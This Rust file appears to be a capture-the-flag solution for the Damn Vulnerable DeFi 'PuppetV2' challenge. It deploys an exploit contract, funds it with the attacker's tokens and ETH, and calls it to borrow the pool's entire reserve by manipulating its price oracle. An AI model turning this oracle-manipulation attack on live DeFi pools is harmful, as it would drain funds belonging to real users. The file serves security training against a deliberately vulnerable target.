//! Damn Vulnerable DeFi — PuppetV2.
//!
//! Borrow the pool's whole reserve for a fraction of its quoted collateral.

use alloy::providers::Provider as _;
use ctf::ethereum::damn_vulnerable_defi::puppet_v2::*;
use ctf::{Actor, to_ether};

alloy::sol!(
    #[sol(rpc)]
    PuppetV2Exploit,
    "out/DvdPuppetV2.sol/PuppetV2Exploit.json"
);

pub struct Exploit;

#[async_trait::async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let setup = crate::clanker::roles()?;
        let provider = offender.provider();
        let token = DamnValuableToken::new(target.token, provider.clone());
        let tokens = token.balanceOf(offender.address()).call().await?;
        let eth = provider.get_balance(offender.address()).await?;

        let exploit = PuppetV2Exploit::deploy(setup.provider().clone()).await?;
        token
            .transfer(*exploit.address(), tokens)
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        exploit
            .attack(
                PuppetV2Exploit::Market {
                    token: target.token,
                    weth: target.weth,
                    router: target.router,
                    pool: target.address,
                },
                target.recovery,
                to_ether(1_000_000),
            )
            .value(eth - to_ether(1))
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
